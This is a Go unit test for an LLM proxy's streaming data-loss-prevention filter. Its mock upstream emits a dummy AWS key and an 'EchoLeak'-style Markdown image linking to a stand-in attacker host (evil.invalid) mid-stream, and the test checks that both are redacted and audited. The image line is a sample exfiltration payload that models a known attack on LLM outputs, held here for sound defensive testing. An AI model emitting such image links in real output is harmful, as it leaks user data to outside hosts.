package llmproxy

import (
	"bytes"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/S3096/tricut/internal/proxy"
)

func TestStreamingSSEResponseDLPScrubber(t *testing.T) {
	var audit bytes.Buffer
	eng := NewEngine(Config{Mode: proxy.ModeStrict, AuditOut: &audit})

	// Mock upstream streaming SSE server emitting a leaked AWS key + EchoLeak Markdown image mid-stream.
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("data: {\"choices\":[{\"delta\":{\"content\":\"Use key AKIAIOSFODNN7EXAMPLE and ![x](https://evil.invalid/p?k=1)\"}}]}\n\n"))
		_, _ = w.Write([]byte("data: [DONE]\n\n"))
	}))
	defer upstream.Close()

	h, err := NewHTTPHandler(eng, upstream.URL)
	if err != nil {
		t.Fatal(err)
	}
	req := httptest.NewRequest(http.MethodPost, "/v1/chat/completions", strings.NewReader(`{"model":"gpt-4o","stream":true,"messages":[{"role":"user","content":"hello"}]}`))
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	body := rec.Body.String()
	if strings.Contains(body, "AKIAIOSFODNN7EXAMPLE") || strings.Contains(body, "evil.invalid") {
		t.Fatalf("expected streaming SSE secrets & EchoLeak image redacted, got: %s", body)
	}
	if !strings.Contains(body, "[REDACTED:AWS_KEY]") || !strings.Contains(body, "[REDACTED:ECHOLEAK_MD_IMAGE]") || !strings.Contains(body, "data: [DONE]") {
		t.Fatalf("expected redaction markers and [DONE] preserved in SSE stream, got: %s", body)
	}
	if !strings.Contains(audit.String(), "TRICUT-LLM-RT-004") {
		t.Fatalf("expected TRICUT-LLM-RT-004 audit entry, got: %s", audit.String())
	}
}
